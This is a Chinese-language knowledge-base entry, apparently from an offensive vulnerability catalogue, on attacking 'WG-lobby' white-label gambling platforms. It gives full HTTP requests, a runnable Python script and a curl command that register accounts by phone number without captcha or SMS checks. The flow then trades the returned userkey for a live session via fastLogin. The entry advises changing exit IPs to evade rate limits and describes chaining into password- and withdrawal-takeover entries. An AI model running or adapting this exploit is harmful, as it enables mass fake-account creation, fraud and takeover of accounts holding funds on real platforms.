# WG-lobby 系白标盘：plain 通道手机号注册免验证 + fastLogin 仅凭 userkey 换会话

## 0. 适用范围
- 目标：WG-lobby 系白标资金盘 `/hall/api` 网关（Go BFF + siteCode 多租户，前端 rolldown/Vite SPA）。
- 本条目只讲 **plain（x-data-mode: plain）通道**这一条链：
  `POST /hall/api/member/register`（手机号注册，无验证码/短信/邀请码）→ 返回 `userkey`
  → `POST /hall/api/member/fastLogin`（只带 userkey）→ 签发 `session_key` + `jwt_token`。
- 同族其它分支（别搞混，判据不同）：
  - `wg-lobby-hall-member-register-lf-bypass-no-captcha-create-me`（id=647）：chipher 信封 + 用户名注册 + 路径尾 `%0a` 过边缘，直接返回 session_key。
  - `wg-lobby-sitecode-1150-register-geetest4-bypass-mass-account`（id=758）：开了 geetest4 滑块的租户。
  - `wg-lobby-hall-member-getfastlogin-statictoken-is-session-sha`（id=1112）：`getFastLogin` 复用公开 staticToken 的 guest 会话问题。

## 1. 前置
1. `/hall/api` 前缀可达（CDN 落地域 / CloudFront / ELB 门面均可）。
2. **必须直连**：Python `requests.Session().trust_env = False`，curl 加 `--noproxy '*'`。
   否则代理页/CF 挑战页会返回 200 HTML，这是本类目标最常见的假阳性来源。
3. 一个公开 staticToken（不是用户凭据）：
   - `GET /hall/api/lobby/config/getSiteConfig.json`（带 `siteCode` 头），或
   - 首页 / 前端 JS 内联配置里 grep `token`，或
   - `GET /hall/api/gohal/getSysInfo?os_type=2`（带 `siteCode`、`currency`）→ `data.token`。
4. 请求头统一：
   ```
   siteCode: <租户号>
   currency: <该租户币种，如 BRL/USDT>
   x-data-mode: plain
   x-version: 9
   platformType: 5
   devicetype: 3
   token: <公开 staticToken>
   Content-Type: application/json
   ```
5. 自备测试手机号（目标租户号段格式，例如巴西 11 位 `419XXXXXXXX`），**不要批量刷真实号段**。

## 2. 请求三连（每步都要有回显）

### 2.1 注册（命中即得 userkey）
```http
POST /hall/api/member/register HTTP/1.1
Host: <TARGET_HOST>
siteCode: <SITE_CODE>
currency: <CURRENCY>
x-version: 9
platformType: 5
devicetype: 3
x-data-mode: plain
token: <STATIC_TOKEN>
Content-Type: application/json

{"mobilePhoneNumber":"<PHONE>","passwd":"<PASSWORD>","registerType":0}
```
期望：
```http
HTTP/1.1 200
Set-Cookie: token_user=<REDACTED>; Max-Age=864000; path=/; secure; HttpOnly

{"code":1,"msg":"返回成功","data":{"userkey":"<REDACTED>","mz_uid":704043061,
 "deviceFingerprint":"...","needApprove":false,"mz_event_id":"reg_704043061"}}
```
要点：**没有**任何 `geetest`/`captcha`/`code`/`smsCode`/`inviteCode` 字段；
`register_validate_mode=1`、`registerRequiredCaptcha=0` 时即为该形态，但判据以「不带验证码仍 code=1」为准。

### 2.2 fastLogin（userkey → 会话）
```http
POST /hall/api/member/fastLogin HTTP/1.1
Host: <TARGET_HOST>
siteCode: <SITE_CODE>
currency: <CURRENCY>
x-data-mode: plain
token: <STATIC_TOKEN>
Content-Type: application/json

{"userkey":"<2.1 的 data.userkey>"}
```
期望：
```json
{"code":1,"data":{"session_key":"<REDACTED>","jwt_token":"eyJhbGciOi...",
 "currency":"BRL","nickname":"...","game_gold":0}}
```
`session_key` 即可作为 `token` 头访问登录态接口（会员信息、充值/提现/代理面）。

### 2.3 证真（账号真实落库）
同一手机号再注册一次：
```json
{"code":1031,"errorCode":41031031,
 "msg":"O número do celular foi vinculado a outra conta..."}
```
说明按手机号唯一落库，2.1 不是假回显。换第二个号码同法应再次 `code=1`。

## 3. 可直接跑的最小脚本
```python
#!/usr/bin/env python3
# 用法: python3 reg_flow.py https://<HOST> <siteCode> <currency> <phone> <password>
import sys, json, requests
requests.packages.urllib3.disable_warnings()
HOST, SC, CUR, PHONE, PWD = sys.argv[1:6]

S = requests.Session()
S.trust_env = False          # 关键：不走系统代理，否则假 200

def H(tok):
    return {"siteCode": SC, "currency": CUR, "x-data-mode": "plain",
            "x-version": "9", "platformType": "5", "devicetype": "3",
            "token": tok, "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0"}

# 1) 公开 staticToken（按目标实际接口取，二选一）
r = S.get(f"{HOST}/hall/api/lobby/config/getSiteConfig.json",
          headers={"siteCode": SC, "User-Agent": "Mozilla/5.0"},
          verify=False, timeout=15)
j = r.json() if "json" in r.headers.get("Content-Type", "") else json.loads(r.text)
tok = (j.get("data") or {}).get("token")
if not tok:  # 回退
    r = S.get(f"{HOST}/hall/api/gohal/getSysInfo?os_type=2",
              headers=H(""), verify=False, timeout=15)
    tok = r.json()["data"]["token"]
print("[*] staticToken:", (tok or "")[:8] + "...")

# 2) 注册
body = {"mobilePhoneNumber": PHONE, "passwd": PWD, "registerType": 0}
r = S.post(f"{HOST}/hall/api/member/register", headers=H(tok), json=body,
           verify=False, timeout=20)
print("[register]", r.status_code, r.text[:400])
uk = r.json()["data"]["userkey"]

# 3) fastLogin 换会话
r = S.post(f"{HOST}/hall/api/member/fastLogin", headers=H(tok),
           json={"userkey": uk}, verify=False, timeout=20)
print("[fastLogin]", r.status_code, r.text[:400])

# 4) 证真：同号重发
r = S.post(f"{HOST}/hall/api/member/register", headers=H(tok), json=body,
           verify=False, timeout=20)
print("[dup]", r.status_code, r.text[:300])   # 期望 code=1031
```

curl 等价（关键报文）：
```bash
curl -sS --noproxy '*' --http1.1 -D - \
  -H 'siteCode: <SITE_CODE>' -H 'currency: <CURRENCY>' \
  -H 'x-version: 9' -H 'x-data-mode: plain' -H 'token: <STATIC_TOKEN>' \
  -H 'Content-Type: application/json' \
  -d '{"mobilePhoneNumber":"<PHONE>","passwd":"<PASSWORD>","registerType":0}' \
  'https://<TARGET_HOST>/hall/api/member/register'
```

## 4. 判据汇总
| 现象 | 结论 |
|---|---|
| register HTTP 200 `code=1` + `data.userkey` + `Set-Cookie: token_user` | 匿名建号成功 |
| fastLogin HTTP 200 `code=1` + `data.session_key` / `jwt_token` | userkey 可无口令换会话 |
| 同号二次注册 `code=1031`「已被绑定」 | 账号真实落库（证真） |
| `code=1125/1124` 或要求 captcha 字段 | 该租户开了 geetest，转 kb 758 |
| HTTP 403 短体（13B `403 forbidden`） | 边缘规则拦精确路径，转 kb 647 的 `%0a` 绕法（chipher 通道） |
| 200 但 body 是 HTML | 走了代理/CDN 挑战页，假阳性 |

## 5. 常见失败原因
- **拿到 200 HTML / Cloudflare 页**：没关代理（`trust_env=False` / `--noproxy '*'`），或没带 `siteCode` 头被门面兜底。
- **`token` 无效 / 410xxx**：staticToken 取错（取的是用户 session_key 或过期值）；重新从 getSiteConfig / getSysInfo 取。
- **`currency` 报错**：币种必须是该租户启用的（本族常见 BRL/USDT/CNY/VND/PHP/IDR）；BRL 户用 `BRL`。
- **`code=1031`**：该号码已注册过（可能是自己上一发成功），换号才能继续铸号。
- **`registerType` 非 0**：有些租户 registerType=1 走用户名/邮箱分支，手机号注册固定 0。
- **高频**：同 IP 连续注册会被风控/封号，控制节奏并换出口。

## 6. 影响
- 任意匿名者可按手机号批量创建真实会员（`account_type=2`），无需验证码/短信/邀请码，
  并立即通过 fastLogin 取得完整会话；这是资金盘会员侧充值、提现、代理推广的通用入口。
- 与 kb 647 / 758 / 786（批量铸号、代理建号）、kb 1112（guest 会话）、
  改密/改提现密码系列条目可串联，把「铸号」推到「控制账号资金面」。